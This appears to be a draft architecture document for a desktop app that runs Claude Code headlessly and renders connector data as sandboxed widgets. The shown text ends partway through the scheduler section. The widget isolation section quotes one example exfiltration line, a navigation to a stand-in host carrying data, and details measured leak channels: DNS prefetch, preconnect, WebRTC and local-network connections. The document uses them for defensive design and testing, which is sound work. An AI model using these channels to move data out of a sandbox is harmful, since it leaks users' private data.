# rlxapp architecture

Status: draft for the owner's review, 2026-11-25. It describes the target design and doesn't depend on the skeleton and CI being built in parallel.

Conventions: **(E*n*)**, **(R*n*)** and **(T*n*)** cite the [evidence log](#18-evidence-log) (Claude Code 2.1.332, rlx 0.10.1, Tauri 2.12.7 with tauri-runtime-wry 2.12.5 and wry 0.57.4); rlx file:line links are permalinks to commit `c6b523c3`; **unconfirmed** marks anything not yet checked.

## 1. Goals and budgets

rlxapp is a desktop app for people who don't use a terminal (GTM teams, team leads, working professionals). It runs rlx and Claude Code in the background and shows results as widget dashboards; developers keep the rlx TUI.

**Name** (owner decision): users see **rlx** (rlx.app, window title, menus, installers); `rlxapp` is only the repo. The bundle ID `studio.aisquare.rlx` is fixed before any release, since it keys the app's data, preferences and OS permissions. The bundle's inner executable stays `rlxapp`, so a Linux `/usr/bin/rlx` never clashes with the CLI.

**Stack: Tauri 2, a Rust core and a web UI in the system webview** (owner decision, 2026-11-25, chosen over GPUI).
- **Discord, the visual reference.** Discord's CTO said on X (2026-11-04) that its desktop client is moving from Electron to Rust on GPUI, keeping a webview only for embedded content (YouTube, Activities). Discord itself has announced nothing; both sources report those posts ([InfoQ](https://infoq.com/news/2026/11/discord-rust-rewrite-gpui-zed), [Inven Global](https://www.invenglobal.com/articles/28182/discord-cto-confirms-the-desktop-and-mobile-apps-are-being-rebuilt-in-rust)).
- **Why a webview for us.** Agent-made HTML widgets are that kind of embedded content and the app's core, so a pure-Rust UI would still need a webview for most of the screen.

| Budget | Target | How it is measured |
|---|---|---|
| Installer | ≤ 25 MB | CI fails a `.dmg`, `.exe` or `.deb` over the limit and only reports the `.AppImage`, which bundles WebKitGTK and is likely far larger (unverified). |
| Idle RAM | ≤ 150 MB | Release build, default window on cached data, 30 s idle, no run in flight, median of 3: `phys_footprint` (macOS), private working set (Windows) or PSS (Linux), summed over the app and its webview helpers, with summed RSS as a secondary number. rlxd is outside this measure, reported separately. |
| Cold start | ≤ 1.5 s | Process spawn to first dashboard paint (`performance.mark`), median of 5 launches after a full quit, Apple silicon. |

Known risk: WebKitGTK on Linux, tested in CI from the first commit.

## 2. Process model

```mermaid
flowchart TB
  subgraph APP["Tauri 2 shell: the rlxapp process plus webview helpers"]
    UI["Web UI: React and TS in the system webview"]
    WID["Widget webview, macOS and Windows, no capabilities: host page plus sandboxed iframes"]
    subgraph CORE["Rust core"]
      BUS["Event bus to the UI"]
      SUP["Process supervisor"]
      SCH["Scheduler"]
      GATE["Send gate and approvals"]
      STO[("Storage: SQLite and files")]
      ENG["Engine interface"]
      FAKE["FakeEngine: scripted, replayed"]
    end
  end
  subgraph RLX["rlx 0.11.0"]
    RLXD["rlxd, Rust daemon: headless runs, PTY host, user scheduler, event push"]
    PY["rlx Python: orchestration, fleet, board, TUI for Developer mode"]
  end
  CC["Claude Code headless: claude -p, stream-json"]
  CCI["Claude Code interactive, in rlxd PTYs"]
  CLOUD["Anthropic and claude.ai: model, MCP connectors"]

  UI -->|"commands"| BUS
  BUS -->|"events"| UI
  BUS -->|"eval"| WID
  WID -->|"actions (widget scheme)"| BUS
  BUS --- SCH
  BUS --- GATE
  BUS --- STO
  SCH --> ENG
  ENG -.->|"until rlx 0.11.0"| FAKE
  ENG -->|"client crate"| RLXD
  SUP -->|"start, watch, restart"| RLXD
  PY --- RLXD
  RLXD --> CC
  RLXD --> CCI
  CC --> CLOUD
  CCI --> CLOUD
  RLXD -->|"every tool call, ask F"| GATE
```

- **Process supervisor.** Starts, watches and restarts rlxd, and stops the app's rlx processes around upgrades (§11). rlxd owns run process trees and outlives the app, but the app is the gate (§8.1): with no app gate client connected, every tool call is denied and no scheduled job fires (§6).
- **Engine interface.** The only boundary to agentic work, all of which goes through rlx (§15); the core never spawns `claude`. `RlxEngine` reaches rlxd over a local socket through rlxd's client crate, compiled in while rlxd upgrades with rlx. So `hello()` compares protocol versions first, and a mismatch reports `Incompatible` and offers an update.
- **The gate is fixed when the engine is built** and keyed by run ID, so runs re-attached or resumed after a restart stay gated.

```rust
#[async_trait]
pub trait Engine: Send + Sync {
    async fn hello(&self) -> Result<EngineInfo>;                   // protocol version handshake
    async fn status(&self) -> Result<EngineStatus>;
    async fn sign_in(&self) -> Result<BoxStream<'static, SignInStep>>;
    async fn connectors(&self) -> Result<Vec<Connector>>;          // §4
    async fn accounts(&self, refresh: bool) -> Result<Vec<ClaudeAccount>>; // §4.1: connectors by account
    async fn connect_connector(&self, account: &str, connector: &str) -> Result<BoxStream<'static, ConnectorSignInStep>>;
    async fn run(&self, req: RunRequest) -> Result<RunId>;
    async fn runs(&self) -> Result<Vec<RunSummary>>;               // everything rlxd knows, live or ended
    async fn attach(&self, run: &RunId, from_seq: u64) -> Result<BoxStream<'static, Seq<RunEvent>>>;
    async fn resume(&self, run: &RunId, reply: Option<String>) -> Result<()>; // only runs rlxd reports dead
    async fn cancel(&self, run: &RunId) -> Result<()>;
}
// Built as RlxEngine::connect(socket, gate) or FakeEngine::new(scenario, gate).
pub struct RunRequest {
    pub id: RunId,                       // chosen by the core; also Claude Code's --session-id
    pub kind: RunKind,       // Task | WidgetRefresh | Watch | Check | SendExecutor | WidgetAuthor | ParseInstruction
    pub prompt: String,
    pub mount: Mount,                    // NoTools (--tools "" --strict-mcp-config) | Connectors(Vec<String>)
    pub needs_connectors: Vec<String>,   // the run's connectors: Auto routes on them (§4.1); "connected" in system/init (§4)
    pub account: AccountChoice,          // Auto | Pinned(account id) (§4.1)
    pub output_schema: Option<serde_json::Value>,
    pub persist: bool,                   // false = --no-session-persistence (§14)
}
#[async_trait]
pub trait ToolGate: Send + Sync {        // sees every call (§8.1); unreachable = deny
    async fn decide(&self, run: &RunId, call: &ToolCall) -> Decision;
}
pub struct ToolCall { pub tool: String, pub input: serde_json::Value }
pub enum Decision { Allow, Deny { reason: String }, Draft { draft: DraftId } } // Draft also denies the call
pub struct Seq<T> { pub seq: u64, pub event: T }
pub enum RunEvent {
    Started { connectors: Vec<(String, ConnectorStatus)> },
    Text { delta: String },
    ToolCall(ToolCall),
    ToolResult { tool: String, raw: serde_json::Value },  // unconfirmed (§8.2)
    RateLimited { until: Option<Timestamp> },
    Question { text: String },
    Finished { status: RunStatus, output: Option<serde_json::Value> },
}
pub enum EngineStatus { NotInstalled, Installing { pct: u8 }, Incompatible { protocol: u32 },
                        SignedOut, Ready { account: String, plan: String } }
pub enum SignInStep { OpenUrl(Url), Waiting, SignedIn { account: String }, Error { message: String } }
```

`FakeEngine` (scripted scenarios, recorded stream-json replay) implements the same types, so the UI shell and tests build on them now. `RunEvent` maps stream-json (E6): `system/init` → `Started`, `assistant` → `Text`/`ToolCall`, `rate_limit_event` → `RateLimited`, `result` → `Finished`; the tool-result event is unconfirmed.

## 3. Auth and Claude sign-in without a terminal

Claude Code is the only auth; the app has no accounts or tokens. `claude auth status --json` reports `loggedIn`, `authMethod: "claude.ai"` and `subscriptionType` (E3, E4); `RlxEngine.status()` reads `rlx --json accounts list` (R3), version-pinned until it has a `schema_version` (ask A). AISquare's own `rlx login` (R2) never appears in the app.

**Sign-in without a terminal.** **Sign in with Claude** calls `Engine.sign_in()`, streaming `open_url` (opened in the system browser), `waiting`, then `signed_in` or `error`.
- `rlx accounts add` refuses `--json` and needs a TTY ([accounts.py:1197-1210](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/accounts.py#L1197-L1210)). Ask G: a non-TTY sign-in emitting these steps as JSON lines.
- `claude auth login` defaults to `--claudeai` (E3); whether it completes without a TTY is unconfirmed. Last resort: a hidden pseudo-terminal that surfaces only the URL.

**Keychain (ask E, answered by reading rlx's code, not by a live test).** rlx reads Claude Code's login via `/usr/bin/security` ([claude_accounts.py:1069](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/core/claude_accounts.py#L1069)), normally on the item's access list, so a GUI app triggers no prompt. Two cases still prompt:
- a locked Keychain shows its unlock dialog (rlx waits 5 s, [:1071](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/core/claude_accounts.py#L1071));
- if the access list lacks `security` (the item was made another way, or edited), macOS asks; a Deny returns an rlx error ([:1278](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/core/claude_accounts.py#L1278)) the app shows with a fix-it hint.

The app never reads the item itself: it isn't on the access list. A Finder-launched app lacks the shell profile's variables, so the app reads `PATH`, `CLAUDE_CONFIG_DIR` and `CLAUDE_SECURESTORAGE_CONFIG_DIR` once from a login shell (`$SHELL -lc`) and passes them to rlx; the item name is hashed from the last two ([:1139](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/core/claude_accounts.py#L1139)).

**Never pass `--bare`:** it skips OAuth and the keychain (E2). The app's own model calls are engine runs on the user's plan; usage comes from `rlx --json accounts list --usage` (R3).

## 4. Connectors

Slack, Gmail and others are claude.ai MCP connectors on the user's account, mounted by Claude Code under a claude.ai login; the app never holds their credentials.

**Headless runs load them, with a race (E6, E9).** From an empty directory with `--setting-sources project`, `system/init` lists `claude.ai <Connector>` servers (`mcp_servers`), their `mcp__claude_ai_<Connector>__<tool>` tools and `apiKeySource: "none"`, but only what has connected by then:
- stdin left open: both connectors `connected`, 67 tools (E6); or one `connected`, one `pending`, 8 tools (E9);
- stdin closed (`</dev/null`): `mcp_servers: []`, no connector tools (E9).

Unconfirmed: whether a `pending` connector becomes usable mid-run, and headless tool calls (none made, by rule).

**Mounting.** `--tools ""` removes only built-in tools: E6 used it and still mounted 67 connector tools. Tool-less runs add `--strict-mcp-config` with no `--mcp-config`, which mounted nothing in one run (E11); the gate denies their calls anyway.

**So a run confirms its connectors.** If `system/init` lacks a `connected` entry for any of `needs_connectors`, the core cancels and retries with backoff (3 tries), then marks it `needs-auth` or `failed`. An unconfirmed run's output is discarded: a widget never shows an empty "nothing needs you", only its last good data, marked stale. Ask J moves this into rlxd.

**Path:** core → `Engine` → rlx → Claude Code → claude.ai. Today `rlx --json connectors list` is a hidden stub exiting 70 (R4, [app.py:249](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/cli/app.py#L249), [connectors.py:8-25](https://github.com/AISquare-Studio/rlx/blob/c6b523c3/src/aisquare/services/connectors.py#L8-L25)). **Connect Slack** opens claude.ai's connector settings (URL unconfirmed); `claude mcp login <name>` (E5) is a re-auth candidate, non-TTY behaviour unconfirmed.

```ts
interface Connector {
  id: string;
  status: "connected" | "needs-auth" | "pending" | "failed";
  tools: { name: string; access: "read" | "write" | "unknown" }[];
}
type SendAdapter = {          // shipped data, one per send tool
  tool: string;               // e.g. Slack's post-message tool
  destination: string;        // JSON path in the tool input, e.g. "$.channel"
  recipients?: string[];      // e.g. Gmail "$.to", "$.cc", "$.bcc"
  body: string;               // "$.text"
  thread?: string;
  format: "slack-mrkdwn" | "html" | "text" | "markdown" | "multipart";
  deleteTool?: string;        // Undo after sending, where one exists
};
```

**Access and send adapters are data, not code.** Access comes from MCP `readOnlyHint` (ask H), else a shipped table, else name heuristics (`get`, `list`, `search`, `read`); unmatched tools are `unknown`, treated as writes. Access never lets a call skip the gate (§8.1), and heuristics only label tools: a refresh may call a tool only if `readOnlyHint` or the table marks it read, since writes can look like reads (`mark-as-read`). A send adapter tells the core where a send tool keeps destination, recipients, body, thread and format, to append the sign-off, check `maxChars` and match destinations; the claude.ai tools' paths are unconfirmed. A write tool without one only produces a raw Draft for the owner: no standing approval, no Auto.

### 4.1 Connector-aware accounts (task #23)

People connect each connector on only one of their Claude accounts, or one set per company. So the unit is **(account, connector, status)**, not whether a connector exists, and two accounts can sign the same connector in to different workspaces.

- **The map.** `Engine::accounts` mirrors `rlx accounts connectors [--refresh] --json`: per account, its id (`slot-1`), a label (`slot 1 (work)`, never an email), its weekly headroom and any usage limit, and each connector it lists with its status (`connected`, `needs-auth`, `failed`), its kind (claude.ai or local) and, where the connector can say, the workspace it signs in to. It lives in the rlx home, so every device shares it; the pickers show when it was checked, with a Refresh.
- **Connect.** `Engine::connect_connector` signs a connector in on one account (rlxd's `connectors.login`, `claude mcp login` in that account's home). The FakeEngine flips the status after a mock sign-in.
- **The rule** (`src/core/accounts.ts`, pure, unit-tested). Auto takes an account where ALL the run's connectors are connected, then the most headroom, ties in slot order. A pin wins: the run goes there or waits, never elsewhere.
  - **Identity:** when the qualifying accounts sign a connector in to different workspaces, Auto asks once, and the answer is a routing preference.
  - **Limits:** when every qualifying account is usage-limited, nothing moves silently. The run waits, and the owner sees, e.g., "Slack is only connected on slot 1, limited until 17:00. Connect Slack on another account to avoid waiting.", with Wait and "Connect Slack on slot 2".
- **Who decides.** Requests carry the owner's choice (`account: auto | pinned`) and their connectors (`needs_connectors`); the host routes Auto by the same rule. The core checks the route first, and holds a widget refresh or a wake that can't go where it should: the widget shows why in place of its data, and the agent's channel says why it didn't wake.
- **Where it's stored.** Pins on widgets and agents, and the routing preferences (`connectorAccounts`), are host settings, so every device routes the same way.
- **On screen.** Every widget that runs anything (not the clock, timer or pomodoro) and every agent has a "Using account" picker: Auto, or a pinned account, with each account's line for that widget's connectors ("slot 1 · Slack ✓", "slot 2 · Slack needs sign-in", "slot 4 · no Slack"). A broken one offers Connect.

## 5. Widget runtime

**Build once, extend automatically.** A widget is a manifest, one self-contained HTML file and an optional data job; the core runs the job through the engine and hands the widget validated JSON to render. Connectors plug in through data jobs, never per-service UI code.

### 5.1 Manifest

```ts
type WidgetManifest = {
  schemaVersion: 1;
  id: string;                  // "slack-digest"
  version: number;             // bumped on every change; old versions kept
  title: string;
  source: "builtin" | "agent" | "user";
  size: { w: number; h: number };    // grid cells, 1–4
  entry: "index.html";         // one file, ≤ 512 KB, inline JS/CSS
  data?: DataJob;              // absent for clock/timer/pomodoro
  actions: ("openUrl" | "notify" | "draftSend" | "refresh")[];
  settings?: JSONSchema;
  state?: JSONSchema;          // validates setState, e.g. cursor: string ≤ 128 chars
};
type DataJob = {
  connector: string;           // "claude.ai Slack"
  tools: string[];             // read tools only; the gate denies anything else
  prompt: string;              // template: {{settings.*}} {{state.cursor}} {{owner}}
  output: JSONSchema;          // validated again by the core
  every: { minutes: number } | { cron: string };
  runWhen: "app-open" | "background";   // window open, or app running in the tray; never with the app quit (§6)
  catchUp: "once" | "skip";   // rlxd's catch_up, applied when the app reconnects (§6)
};
```

### 5.2 Data contract

```ts
type ToWidget =   // core → widget
  | { type: "init"; v: 1; widgetId: string; settings: object; state: object; theme: Theme }
  | { type: "data"; v: 1; data: unknown; fetchedAt: string; stale: boolean }
  | { type: "status"; v: 1; status: "refreshing" | "ok" | "needs-auth" | "error" };
type FromWidget = // widget → core
  | { type: "ready" | "refresh"; v: 1 }
  | { type: "setState"; v: 1; state: object }       // ≤ 64 KB, validated against manifest.state
  | { type: "openUrl"; v: 1; url: string }          // https, and only URLs in the current data
  | { type: "notify"; v: 1; title: string; body: string; at?: string }
  | { type: "draftSend"; v: 1; connector: string; destination: string; body: string } // a widget Draft (§8.1)
  | { type: "resize"; v: 1; h: number };
```

Invalid data never reaches the widget (it keeps its last good data and shows `error`); widgets can't call tools, and undeclared actions are dropped. Widget state is widget-written, so the core validates it against `manifest.state` and inserts `{{state.*}}` into prompts quoted as data. `openUrl` is rate-limited, and since a click can't be verified, the core opens only URLs in the current data.

### 5.3 Rendering: the widget webview, sandboxed iframes, CSP, main window

**Per platform in v0:**
- **macOS:** widgets render in the widget webview below; agent-made widgets turn on once the isolation probe passes.
- **Windows:** the same design, but until the probe passes on Windows CI, agent-made widgets are **off** and built-ins only render data: no actions, no IPC.
- **Linux** (CI smoke in v0): no child webview, since it can't be placed (below). Built-ins render as escaped React in the main webview, same data contract; agent-made widgets are **off** until a placement route is proven (§16).

**Why not iframes in the main webview** (T1): on Windows, wry injects init scripts into every subframe, so an iframe gets `__TAURI_INTERNALS__` and a keyed `invoke()`; Tauri counts registered schemes as local; and on Linux an iframe's IPC reports the main frame's URL. So widgets get nothing to call:
- **The widget webview.** One child webview, `widgets`, holds the Home dashboard: a host page the app ships and a sandboxed iframe per widget, placed over the Home area. One for all should keep idle RAM in budget, but it adds a renderer process (unconfirmed; measured as in §1). `Window::add_child` needs Tauri's `unstable` feature (T1), a tracked risk.
- **No capability.** All app commands are declared in an app manifest; without one, Tauri lets local webviews call them unchecked (T1). Capabilities name `webviews: ["main"]`, never a window, which would also match `widgets` (T1). So every command from `widgets` fails "not allowed by ACL", except Tauri's channel fetch, which reads only the caller's own queue, empty since data arrives by `eval` (T1).
- **No IPC needed.** The core passes data in via `Webview::eval` of one fixed function. The host POSTs actions to `rlxwidget://localhost/host/action`, which the core's scheme handler accepts only from the `widgets` label (T1) and the host origin, never a frame's `null`, then validates (§5.2).
- **Linux can't place it.** There `add_child` packs the webview into the window's GtkBox to fill it, and `set_bounds` moves only X11 or GtkFixed children (T1), so position and size are ignored.
- **The scheme stays registered.** A loopback HTTP server would also make widgets non-local but opens a port any local process can reach; with the manifest and webview-scoped capabilities, "local" grants nothing.

Further layers:
- **The iframe.** `<iframe sandbox="allow-scripts">`, **no `allow-same-origin`**, no popups, top navigation or forms: no cookies, storage or host DOM access.
- **Serving.** Widget documents carry their CSP as a header and first `<meta>` (policies below). On Windows, wry swaps the `rlxwidget://` prefix for `http://rlxwidget.` (any host) only in the start URL and serves only `http://rlxwidget.*` (T1), so pages there use `http://rlxwidget.localhost/…` themselves. Every URL keeps the host or ID in the path (`rlxwidget://localhost/<id>/<version>/`, `/host/`): one origin per platform.
- **Images.** Connector images arrive as data URLs fetched by the core. Slack's private files need credentials the app lacks, so they show a placeholder that opens Slack; remote email images (often tracking pixels) are off by default.
- **Navigation.** CSP has no `navigate-to`, so a widget could leak data by navigating itself (`location.href = "https://x/?" + data`). The core denies navigation outside the app's origin and the widget scheme. wry covers every navigation on macOS and Linux but only top-level ones on Windows (T1). There nothing in the core sees a frame's navigation: WebView2's `FrameNavigationStarting` isn't wired, since it needs `unsafe` COM code, which the crate forbids (descoped for v0). **The deny-all proxy meets that precondition on Windows.** The host CSP's frame-src stops a frame's navigation off the scheme before any request, and a navigation GET that does go out reaches only the deny-all proxy (below). The probe's Windows run shows both: frame-src violations, the fixture's ack and 0 requests at its listener, and the host page's navigate GET in the proxy's log. Its "widget frame can't navigate off the widget scheme" check fails CI on any OS if a request gets out.
- **Network.** CSP doesn't govern preconnect: WebKit and WebView2 open a TCP connection for `<link rel=preconnect>` despite `default-src 'none'`, from the host page and from a widget frame (found by the isolation probe), and a hostname can carry data. So the widgets webview sends all its traffic to a deny-all proxy the app owns: a loopback port it holds for its whole life, which closes every connection unread. The widget scheme is served in-process and never reaches it. The widgets webview has a network of its own (a non-persistent data store on macOS, an ephemeral web context on Linux, its own WebView2 environment and user-data folder on Windows), so main's networking is unchanged. macOS 14+ and Windows get the proxy (Linux has it in code, unmeasured, so it isn't eligible). **Agent-made HTML widgets are eligible on Windows only** (once its strict probe passes and the product attaches a widgets webview there): no macOS is, since WebKit's DNS prefetch gets past the proxy (below), and macOS 11-13 has no per-webview proxy at all. Registration checks this at run time, whatever the switch says, and `widgets_policy` reports it (`agentWidgetsEligibility`, `residual: "dns-prefetch-leak"` on macOS). macOS gets declarative widgets only until rlx can turn DNS prefetching off for the widgets webview through a supported, safe path. Built-ins keep to `textContent` everywhere, and main's React may not use `dangerouslySetInnerHTML` or `innerHTML`-style sinks (lint). The OS-capability matrix and the measured set are in `src-tauri/src/widget_host/proxy.rs`. What the proxy doesn't cover, as measured on macOS 27.2 and on every CI run (macOS 26.7, Windows; each side, every target, over http and https):
  - **macOS: DNS prefetch.** WebKit resolves a `<link rel=dns-prefetch>` name through the system resolver, outside the proxy: on macOS 26.7.2 each side's prefetch name reached the probe's DNS listener (A and AAAA), so a widget can put data in a DNS name that reaches the internet's resolvers. Preconnect names go to the proxy and aren't looked up. WebKit's setting for DNS prefetching has no public API (a private `WKPreferences` key, which needs `unsafe` code). This is why no macOS is eligible; the probe keeps it as a gate, recorded as the known reason, so a strict macOS run fails on any other gate.
  - **macOS 14+: the local network**, which Network.framework never proxies. To this Mac (`127.0.0.1`, `localhost`, `::1`, and on macOS 27.2 its own LAN address, which went to the proxy on macOS 26.7.2 in CI) a widget's http preconnect opens an empty TCP connection, and an https one sends a standard TLS ClientHello (no SNI for an IP literal, SNI `localhost` for `localhost`): nothing page-controlled beyond the port and timing. To link-local IPv4 (169.254/16) on the local network it connects directly, at an address and port the page picks. The owner had accepted this residual, with a warning, before the DNS finding. Everything else goes to the proxy: link-local IPv6, ULA, RFC 1918 addresses other than this Mac's (a same-subnet peer included), `.local` and `*.localhost` names, TEST-NET addresses and external names. The probe gates on each of those, per side and target, on macOS too.
  - **WebRTC**, on every OS: a proxy doesn't govern it, so `frames.js`, which removes it from every frame, is its only barrier. With `frames.js` skipped on Windows, TURN over TCP goes to the proxy but STUN/TURN over UDP reaches a loopback listener directly; WebView2 ignores `--force-webrtc-ip-handling-policy=disable_non_proxied_udp` (tried and measured).
  - **Windows: nothing measured gets past it.** Behind the proxy, the widgets' preconnects produced nothing anywhere in CI: no `CONNECT` at the proxy (WebView2 drops most of them), no direct connection to this host, no TCP connection attempt off it (a `netstat` witness, whose positive control is main's direct attempt to its own TEST-NET address), and no DNS lookup. A pair passes if the proxy logged it or nothing saw it at all.
  - **DNS** is measured on every CI run: the probe's zone resolves through its own DNS listener (`/etc/resolver` on macOS, an NRPT rule on Windows), main's names are the positive control, and each widget side's names must get 0 queries.
- **The bridge.** The host posts `init` and a `MessageChannel` port to `iframe.contentWindow` (target `"*"`: the origin is opaque) and accepts only messages from that iframe, validated and rate-limited (20/s); the core re-validates actions.
- **The isolation probe** runs in the skeleton tests on macOS and the native end-to-end tests on Windows CI, with one rule for every channel on every platform. From the host page and from a widget iframe, raw channels (`chrome.webview.postMessage`, `webkit.messageHandlers`, an `ipc://` fetch) may or may not deliver (T1: WebKit takes messages from any frame; `invoke()` falls back to `postMessage`). What must hold:
  - every app and plugin command is rejected, by the missing key or the ACL, with the channel fetch the only exemption;
  - a test-build canary command records 0 calls;
  - the action route rejects the main webview and frames;
  - `fetch`, keepalive `fetch`, beacons (`pagehide` too), self-navigation, `RTCPeerConnection`, `dns-prefetch` and `preconnect` to a local listener reach nothing, since the widgets webview runs behind its deny-all proxy;
  - each side's preconnect to every destination class (this host, the local network, off the machine; http and https) reaches only the proxy, by its CONNECT log (on Windows, or nothing at all, by a `netstat` witness), except the macOS local-network residual, which is recorded; no widget name reaches the probe's DNS listener (on macOS, the `dns-prefetch` names do: the known reason macOS isn't eligible);
  - main's preconnect still reaches its control listener, and its off-machine preconnects never reach the widgets' proxy: main isn't behind it.

  For information only (unconfirmed): wry hooks just WebView2's top-level `WebMessageReceived` (T1), so a WebView2 iframe's `postMessage` may never arrive. Until the probe passes on a platform, "no network" and "no IPC" are unconfirmed there, and agent-made widgets stay off.
- **The main window is privileged:** its IPC approves Drafts and approvals and enables Auto, and it shows connector and agent text. So:
  - that text renders only as escaped text or sanitized markdown (no raw HTML or remote images; links show their real host and open through the core);
  - **Approve** sends the draft ID and the hash of what was shown, and the core refuses if the draft changed;
  - activating an approval or enabling Auto needs a core-built native dialog;
  - its CSP allows no frames.

The policies:

```
widget  default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:;
        connect-src 'none'; frame-src 'none'; form-action 'none'; base-uri 'none'
host    default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline';
        frame-src rlxwidget: http://rlxwidget.localhost; connect-src 'self'
main    default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:;
        connect-src ipc: http://ipc.localhost; frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'
```

### 5.4 Agent-made widgets: create, store, update

**Declarative by default** (owner decision, 2026-11-26). An agent doesn't write code for a widget: it describes one, and rlx draws it with its own calm components. Zero network risk on every OS, and always on-brand. Custom HTML widgets are an advanced opt-in (below).

- **The spec** (`src/core/widgetSpec.ts`, `specVersion: 1`) is core data on its `WidgetInstance`: `id`, `title`, an optional `icon`; a `source`, either one pinned connector read (`connector`, a read `tool`, a fixed `input`: a no-turn data job, §8.2's `WatchJob`, ask H) or the output of an agent's latest run; `refresh.everyMin`; `mode` (silent, or loud: a refresh that finds new data notifies); an optional `account` (Auto or pinned, task #23); an optional https `link`; a `layout`, one of list, table, metric (a number and a delta), chart (line or bar), checklist, text (a safe markdown subset), key–value, progress, each with field mappings from the data; and an `empty` state.
- **Validation.** A strict validator takes a JSON snapshot of what it is given and checks only that, which it then returns: nothing that changes during serialization (a hidden `toJSON`, an accessor, a sparse array) can differ between what was checked and what is kept. It rejects unknown keys anywhere, any key asking for HTML, scripts or styles, markup, a script URL, bidi overrides or zero-width characters in any text, field paths that could reach a prototype, and any link that isn't https. The core's gate is the validator plus the source: a connector source must use one of that connector's read tools, and an agent source one of the owner's agents. It runs on add, at load for every stored widget, and before every refresh, so a stored spec that fails (a changed host blob, a tool reclassified) never runs and its tile says why; the renderer validates again before drawing. rlxd must also refuse a pinned call to a tool that isn't read-only (follow-up).
- **Links.** URLs appear only as source links: the spec's `link` and the link field a layout maps. The core opens one only after a click, and only if it is in that widget's current data (`Core.openLink`, as §5.2's `openUrl`), by handing it to the engine (`Engine.openLink`: the system browser). The main window never opens a window itself.
- **Rendering.** Built-in React components in main, on the calm tokens, with every value as escaped text: no iframe, no widgets webview. A pure view step turns any data into capped plain strings and numbers first, so hostile or malformed data can't crash Home (fuzzed in the tests).
- **Create.** "Ask &lt;Agent&gt; to make a widget": a tool-less `WidgetAuthor` run on the Ask widget's "Using account" (§4.1; a held account says why and runs nothing) returns `{spec}` (`Core.proposeWidget`); the core validates it, checks the tool is one of that connector's read tools, dry-runs one refresh, and the owner sees a calm preview, then **Add**, **Edit** (title, layout, how often, source, quiet or notify; the spec's JSON in Developer mode) or **Discard**.
- **Accounts (§4.1).** A connector-read widget's refreshes, and its preview's dry run, use its "Using account" route; where that route isn't ready they run nothing and the tile (or the preview) shows the account notice. The widget's own choice wins over an `account` its spec names (Add copies the spec's onto the widget). An agent-output widget runs nothing itself, so it has no picker and is never held.
- **Refresh.** A pinned read takes no model turn. A refresh that returns the same data as last time shows "Nothing new, no Claude usage"; a loud widget notifies only when a later refresh finds new data.
- **Custom HTML widgets (advanced).** `HostSettings.customHtml`, a host setting through the Engine, off by default, written only by `Core.setCustomHtml` (the service-settings path can't carry it). Turning it off forgets the confirmed residuals, so turning it on again asks again. Turning it on reads this device's eligibility and residual from the core's `widgets_policy` (§5.3): it can't turn on where the device isn't eligible (macOS today, DNS prefetch; Linux, unmeasured); where the policy reports a residual rlx can describe (macOS once DNS prefetching is off: the local network and this Mac), the owner must read and confirm its warning first, and the host records the confirmed residual; an unknown residual fails closed. While it's off the HTML path is never offered: the WidgetAuthor schema has no place for HTML, the core refuses to add an HTML widget, and an existing one shows a calm off state with no frame and no data job. While it's on, the agent may also offer an HTML version, labelled "Custom HTML", which runs in the widget host as before (≤ 512 KB). It keeps its spec: its data job is the spec's pinned read, on the spec's interval, mode and account, through the same gate. Its preview shows the proposal's dry-run sample under an id of its own (the host registers an id and version once).
- **Store.** Declarative specs live in the host's app settings with Home's widgets. HTML widgets: `widgets/<id>/<version>/{manifest.json,index.html}` plus a SQLite registry row. Built-ins are read-only; **Customize** copies one.
- **Update.** "Only show DMs" makes a new version: previewed, one-click apply, reversible; added tools show as a diff. After three validation failures in a row the widget offers **Fix with &lt;AgentName&gt;**.

### 5.5 A new connector gets a widget with zero new code

A new connector in `Engine.connectors()` gets a `generic-connector` instance from a template: the connector, its read tools and a generic prompt ("up to 10 recent items that matter to {{owner}}; set needsYou when …"). One schema and renderer serve all:

```ts
type Feed = { summary: string; items: { title: string; subtitle?: string; time?: string;
              url?: string; needsYou: boolean; why?: string }[] };   // schemas/feed.v1.json
```

No Rust or TS change per connector; **Make it better** hands it to §5.4.

### 5.6 First widgets

Owner decisions, 2026-11-25:

| Widget | Data job | Shows | Actions |
|---|---|---|---|
| Slack digest | Every 15 min (adjustable); incremental via `state.cursor` | The agent judges intent: in the owner's channels it flags questions and requests aimed at them, @mention or not; the rest is summarized | Open; **Draft reply** |
| Gmail dashboard | Every 15 min; digest daily | Five sections, one `Feed` each: needs a reply (with a drafted reply), important unread, key senders (owner-chosen), a daily digest with drafted replies, today's meetings (owner question 5) | Open; **Review draft** |
| Clock, timer, pomodoro | None | — | `notify {at}`, fired by the core even if the widget is unloaded |
| Generic | §5.5 | `needsYou` | Open; Draft |

Drafted replies are proposed as data, never tool calls; the core turns them into owner-only Drafts (§8.1).

## 6. Scheduler and long-running tasks

Jobs are the `RunKind`s (§2), all engine runs; a `Watch` evaluates an approval trigger (§8.2).

```mermaid
stateDiagram-v2
  state "needs-you" as needs_you
  [*] --> queued
  queued --> running
  running --> needs_you: question, auth, blocking denial
  needs_you --> running: owner answers
  running --> done
  running --> failed
  queued --> failed: cancelled
  needs_you --> failed: cancelled or expired
```

- **needs-you:** a question, a connector that failed its init check (§4), or a denied call that stopped the run. Drafts don't hold runs: the write call is denied with "saved as draft; do not retry", the run carries on, and the Draft waits in Inbox (§8.1). The tray badge counts both.
- **Streaming:** `RunEvent`s go to the transcript and the event bus with their `seq`; runs on screen get partial text (`--include-partial-messages`, E2).
- **Concurrency:** at most 2 tasks; refreshes run singly and coalesce; `RateLimited` backs everything off; refreshes pause above a plan-usage threshold.
- **Cancel:** `Engine.cancel()` has rlxd kill the run's process tree; the run becomes `failed {reason: "cancelled"}`, keeping partial output.
- **Reconcile on launch.** rlxd outlives the app, so the core calls `runs()`:
  - runs still live are re-attached from the last stored `seq`;
  - Tasks rlxd reports dead are resumed (from the session ID, ask I), and refreshes rerun;
